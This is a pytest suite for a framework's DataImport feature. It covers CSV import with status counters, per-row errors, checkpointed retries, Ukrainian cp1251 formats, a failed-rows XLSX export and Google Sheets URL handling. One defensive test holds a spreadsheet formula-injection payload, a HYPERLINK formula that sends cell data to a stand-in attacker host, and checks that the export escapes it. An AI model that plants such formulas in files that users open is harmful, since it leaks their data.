"""DataImport.run() end to end: a stored CSV into a test DocType."""

import base64
import io

import openpyxl
import pytest

TARGET = {
    "name": "ImportRunTarget",
    "label": "Import Run Target",
    "module": "core",
    "fields": [
        {"fieldname": "title", "label": "Title", "fieldtype": "Data", "unique": True},
        {"fieldname": "amount", "label": "Amount", "fieldtype": "Currency"},
        {"fieldname": "qty", "label": "Qty", "fieldtype": "Int"},
        {"fieldname": "due", "label": "Due", "fieldtype": "Date"},
        {"fieldname": "active", "label": "Active", "fieldtype": "Check"},
        {
            "fieldname": "kind",
            "label": "Kind",
            "fieldtype": "Select",
            "options": "Open\nClosed",
        },
        {"fieldname": "region", "label": "Region", "fieldtype": "Link", "options": "ImportRegion"},
    ],
}

REGION = {
    "name": "ImportRegion",
    "label": "Import Region",
    "module": "core",
    "title_field": "region_name",
    "fields": [{"fieldname": "region_name", "label": "Region name", "fieldtype": "Data"}],
}


@pytest.fixture
async def target(ctx):
    from grunt.api.v1.meta import save_doctype

    await save_doctype(doctype_data={**REGION, "__is_new": True})
    await save_doctype(doctype_data={**TARGET, "__is_new": True})
    await ctx.db._session().commit()


async def _import(ctx, content: bytes, filename: str = "rows.csv", **extra) -> str:
    from grunt.storage import files

    stored = await files.store(content, filename, "text/csv")
    doc = await ctx.new_doc(
        "DataImport",
        {
            "doctype_name": "ImportRunTarget",
            "file": files.CONTENT_URL.format(stored["name"]),
            "import_type": "Insert New",
            "dry_run": False,
            "mapping": {"Title": "title"},
            **extra,
        },
    )
    await ctx.db._session().commit()
    return doc.name


async def _run(ctx, name: str) -> dict:
    from grunt.document.api import documents

    di = await documents.get_doc_instance("DataImport", name)
    await di.run()
    return await ctx.db.get_doc("DataImport", name)


async def _titles(ctx) -> list[str]:
    rows = await ctx.db.get_all("ImportRunTarget", fields=["title"], limit=None)
    return sorted(r["title"] for r in rows)


@pytest.mark.asyncio
async def test_run_stores_status_and_counters(ctx, target):
    """The state used to live only in memory - the row stayed Pending."""
    name = await _import(ctx, b"Title\nA\nB\n\n,\n")
    row = await _run(ctx, name)
    assert row["status"] == "Success"
    assert (row["total_rows"], row["processed_rows"], row["error_count"]) == (2, 2, 0)
    assert await _titles(ctx) == ["A", "B"]


@pytest.mark.asyncio
async def test_failed_row_does_not_break_the_rest(ctx, target):
    """A unique conflict mid-file rolls back that row alone (savepoint)."""
    name = await _import(ctx, b"Title\nA\nA\nB\n")
    row = await _run(ctx, name)
    assert row["status"] == "Partial Success"
    assert row["processed_rows"] == 2
    assert [e["row"] for e in row["error_log"]] == [3]
    assert row["error_log"][0]["values"] == ["A"]
    assert await _titles(ctx) == ["A", "B"]


@pytest.mark.asyncio
async def test_retry_resumes_after_the_checkpoint(ctx, target, monkeypatch):
    """A worker dying mid-import: the retry doesn't insert committed rows again."""
    from grunt.io.doctypes.DataImport import data_import

    monkeypatch.setattr(data_import, "CHECKPOINT_ROWS", 2)
    csv = "Title\n" + "\n".join(f"R{i}" for i in range(5)) + "\n"
    name = await _import(ctx, csv.encode())

    calls = 0
    original = data_import.DataImport._write_row

    async def dying(self, data):
        nonlocal calls
        calls += 1
        # Right after the checkpoint of R0-R1. The test engine lacks the
        # sites' SQLite setup (isolation_level=None), so there a released
        # savepoint commits - a death later on would leave rows committed
        # past the checkpoint, which a site's engine rolls back.
        if calls == 3:
            raise SystemExit("worker killed")
        await original(self, data)

    monkeypatch.setattr(data_import.DataImport, "_write_row", dying)
    with pytest.raises(SystemExit):
        await _run(ctx, name)
    await ctx.db._session().rollback()
    stored = await ctx.db.get_doc("DataImport", name)
    assert (stored["status"], stored["next_row"]) == ("In Progress", 2)

    monkeypatch.setattr(data_import.DataImport, "_write_row", original)
    row = await _run(ctx, name)
    assert row["error_log"] == []
    assert row["status"] == "Success"
    assert row["processed_rows"] == 5
    assert await _titles(ctx) == [f"R{i}" for i in range(5)]


@pytest.mark.asyncio
async def test_semicolon_cp1251_and_local_formats(ctx, target):
    await ctx.new_doc("ImportRegion", {"region_name": "Львівська"})
    csv = (
        "Назва;Сума;К-сть;Строк;Активний;Вид;Область\n"
        "Перший;1 234,56;3;31.12.2025;Так;Open;Львівська\n"
        "Другий;7,5;;01.02.26;ні;closed;\n"
    )
    name = await _import(
        ctx,
        csv.encode("cp1251"),
        mapping={
            "Назва": "title",
            "Сума": "amount",
            "К-сть": "qty",
            "Строк": "due",
            "Активний": "active",
            "Вид": "kind",
            "Область": "region",
        },
    )
    row = await _run(ctx, name)
    assert row["error_log"] == []
    docs = {
        d["title"]: d
        for d in await ctx.db.get_all(
            "ImportRunTarget",
            fields=["title", "amount", "qty", "due", "active", "kind", "region"],
            limit=None,
        )
    }
    first, second = docs["Перший"], docs["Другий"]
    assert float(first["amount"]) == 1234.56
    assert first["qty"] == 3
    assert str(first["due"]) == "2025-12-31"
    assert first["active"] is True
    assert first["kind"] == "Open"
    region = await ctx.db.get_all("ImportRegion", fields=["name"], limit=1)
    assert first["region"] == region[0]["name"]
    assert second["active"] is False
    assert second["kind"] == "Closed"
    assert str(second["due"]) == "2026-02-01"


@pytest.mark.asyncio
async def test_bad_cells_are_row_errors_not_silent_nulls(ctx, target):
    name = await _import(
        ctx,
        b"Title,Amount,Region\nA,abc,\nB,1,Nowhere\n",
        mapping={"Title": "title", "Amount": "amount", "Region": "region"},
    )
    row = await _run(ctx, name)
    assert row["status"] == "Failed"
    errors = [e["error"] for e in row["error_log"]]
    assert "abc" in errors[0]
    assert "Nowhere" in errors[1]
    assert await _titles(ctx) == []


@pytest.mark.asyncio
async def test_value_mapping_and_check_values(ctx, target):
    from grunt.document.api import documents

    name = await _import(
        ctx,
        b"Title,Kind\nA,active\nB,archived\nC,Open\n",
        mapping={"Title": "title", "Kind": "kind"},
    )
    di = await documents.get_doc_instance("DataImport", name)
    report = await di.check_values()
    assert report["unresolved"] == {"kind": ["active", "archived"]}
    assert report["fields"]["kind"]["fieldtype"] == "Select"

    await ctx.db.set_value(
        "DataImport", name, "value_mapping", {"kind": {"active": "Open", "archived": "Closed"}}
    )
    await ctx.db._session().commit()
    row = await _run(ctx, name)
    assert row["status"] == "Success"
    kinds = await ctx.db.get_all("ImportRunTarget", fields=["title", "kind"], limit=None)
    assert {k["title"]: k["kind"] for k in kinds} == {"A": "Open", "B": "Closed", "C": "Open"}


@pytest.mark.asyncio
async def test_dry_run_reports_conversion_errors(ctx, target):
    name = await _import(
        ctx,
        b"Title,Due\nA,32.13.2025\nB,01.01.2025\n",
        mapping={"Title": "title", "Due": "due"},
        dry_run=True,
    )
    row = await _run(ctx, name)
    assert row["status"] == "Partial Success"
    assert [e["row"] for e in row["error_log"]] == [2]
    assert await _titles(ctx) == []


@pytest.mark.asyncio
async def test_dry_run_reports_unmapped_required_field(ctx, target):
    """A required field no column maps fails every row, as the write would (#383)."""
    from grunt.api.v1.meta import save_doctype

    await save_doctype(
        doctype_data={
            "name": "ImportRequired",
            "label": "Import Required",
            "module": "core",
            "fields": [
                {"fieldname": "title", "label": "Title", "fieldtype": "Data", "required": True},
                {"fieldname": "qty", "label": "Qty", "fieldtype": "Int"},
            ],
            "__is_new": True,
        }
    )
    name = await _import(
        ctx,
        b"Qty\n1\n2\n",
        doctype_name="ImportRequired",
        mapping={"Qty": "qty"},
        dry_run=True,
    )
    row = await _run(ctx, name)
    assert row["status"] == "Failed"
    assert [e["row"] for e in row["error_log"]] == [2, 3]
    assert "title" in row["error_log"][0]["error"]


@pytest.mark.asyncio
async def test_failed_rows_xlsx(ctx, target):
    from grunt.document.api import documents

    name = await _import(ctx, b"Title\nA\nA\n")
    await _run(ctx, name)
    di = await documents.get_doc_instance("DataImport", name)
    content, filename = await di.failed_rows_xlsx()
    assert filename.endswith(".xlsx")
    ws = openpyxl.load_workbook(io.BytesIO(content)).active
    assert ws is not None
    rows = list(ws.iter_rows(values_only=True))
    assert rows[0][0] == "Title"
    assert rows[1][0] == "A"
    assert rows[1][1]  # the error


@pytest.mark.asyncio
async def test_failed_rows_xlsx_escapes_formulas(ctx, target):
    """Cells of an untrusted file must not turn into live formulas in Excel."""
    from grunt.document.api import documents

    payload = '=HYPERLINK("https://evil.example/?d="&A1,"x")'
    csv = f'Title,Amount\n"{payload.replace(chr(34), chr(34) * 2)}",abc\n'
    name = await _import(ctx, csv.encode(), mapping={"Title": "title", "Amount": "amount"})
    await _run(ctx, name)
    di = await documents.get_doc_instance("DataImport", name)
    content, _filename = await di.failed_rows_xlsx()
    ws = openpyxl.load_workbook(io.BytesIO(content)).active
    assert ws is not None
    cell = ws.cell(row=2, column=1)
    assert cell.data_type == "s"
    assert cell.value == "'" + payload


@pytest.mark.asyncio
async def test_mute_notifications_skips_webhooks_and_rules(ctx, target, monkeypatch):
    from grunt import core_events
    from grunt.webhook.service import webhook_service

    fired: list[str] = []

    async def fire(session, event, doctype, doc):
        fired.append(doctype)

    async def has_rules(doctype, event):
        fired.append(f"rules:{doctype}")
        return False

    monkeypatch.setattr(webhook_service, "fire", fire)
    monkeypatch.setattr(core_events.rule_index, "has_rules", has_rules)

    name = await _import(ctx, b"Title\nA\n")
    fired.clear()
    await _run(ctx, name)
    assert not [f for f in fired if "ImportRunTarget" in f]

    name = await _import(ctx, b"Title\nB\n", mute_notifications=False)
    fired.clear()
    await _run(ctx, name)
    assert "ImportRunTarget" in fired
    assert "rules:ImportRunTarget" in fired


@pytest.mark.asyncio
async def test_download_failed_rows_api(ctx, target):
    from grunt.api.v1.data_import import download_failed_rows

    name = await _import(ctx, b"Title\nA\nA\n")
    await _run(ctx, name)
    result = await download_failed_rows(name)
    assert result["filename"].endswith(".xlsx")
    assert base64.b64decode(result["content"])[:2] == b"PK"


@pytest.mark.parametrize(
    ("url", "expected"),
    [
        (
            "https://docs.google.com/spreadsheets/d/AbC-1_x/edit#gid=42",
            "https://docs.google.com/spreadsheets/d/AbC-1_x/export?format=csv&gid=42",
        ),
        (
            "https://docs.google.com/spreadsheets/d/AbC/edit?usp=sharing",
            "https://docs.google.com/spreadsheets/d/AbC/export?format=csv",
        ),
    ],
)
def test_google_sheet_csv_url(url, expected):
    from grunt.io.doctypes.DataImport.data_import import google_sheet_csv_url

    assert google_sheet_csv_url(url) == expected


def test_google_sheet_csv_url_refuses_other_hosts():
    from grunt.errors import ApplicationError
    from grunt.io.doctypes.DataImport.data_import import google_sheet_csv_url

    for url in ("https://evil.example/spreadsheets/d/x", "http://docs.google.com/spreadsheets/d/x"):
        with pytest.raises(ApplicationError):
            google_sheet_csv_url(url)


@pytest.mark.asyncio
async def test_google_sheet_fills_the_file(ctx, target, monkeypatch):
    from grunt.io.doctypes.DataImport import data_import
    from grunt.storage import files

    asked: list[str] = []

    async def fetch_file(url, **kwargs):
        asked.append(url)
        return await files.store(b"Title\nFrom sheet\n", "Sheet1.csv", "text/csv")

    monkeypatch.setattr(data_import, "fetch_file", fetch_file)
    doc = await ctx.new_doc(
        "DataImport",
        {
            "doctype_name": "ImportRunTarget",
            "google_sheets_url": "https://docs.google.com/spreadsheets/d/abc/edit#gid=0",
            "dry_run": False,
            "mapping": {"Title": "title"},
        },
    )
    await ctx.db._session().commit()
    assert asked == ["https://docs.google.com/spreadsheets/d/abc/export?format=csv&gid=0"]
    assert doc.file
    row = await _run(ctx, doc.name)
    assert row["status"] == "Success"
    assert await _titles(ctx) == ["From sheet"]


@pytest.mark.asyncio
async def test_private_google_sheet_is_refused(ctx, target, monkeypatch):
    """Not a CSV back (a private sheet answers with a sign-in page, which the
    download refuses by type) - the file is dropped, the save refused."""
    from grunt.io.doctypes.DataImport import data_import
    from grunt.storage import files

    async def fetch_file(url, **kwargs):
        return await files.store(b"%PDF-1.4", "sheet.pdf", "application/pdf")

    monkeypatch.setattr(data_import, "fetch_file", fetch_file)
    with pytest.raises(Exception, match="Google"):
        await ctx.new_doc(
            "DataImport",
            {
                "doctype_name": "ImportRunTarget",
                "google_sheets_url": "https://docs.google.com/spreadsheets/d/abc/edit",
            },
        )
    await ctx.db._session().rollback()
    assert await ctx.db.count("File", filters={"file_name": "sheet.pdf"}) == 0


@pytest.mark.asyncio
async def test_needs_a_file_or_a_sheet(ctx, target):
    with pytest.raises(Exception, match="Google Sheets"):
        await ctx.new_doc("DataImport", {"doctype_name": "ImportRunTarget"})
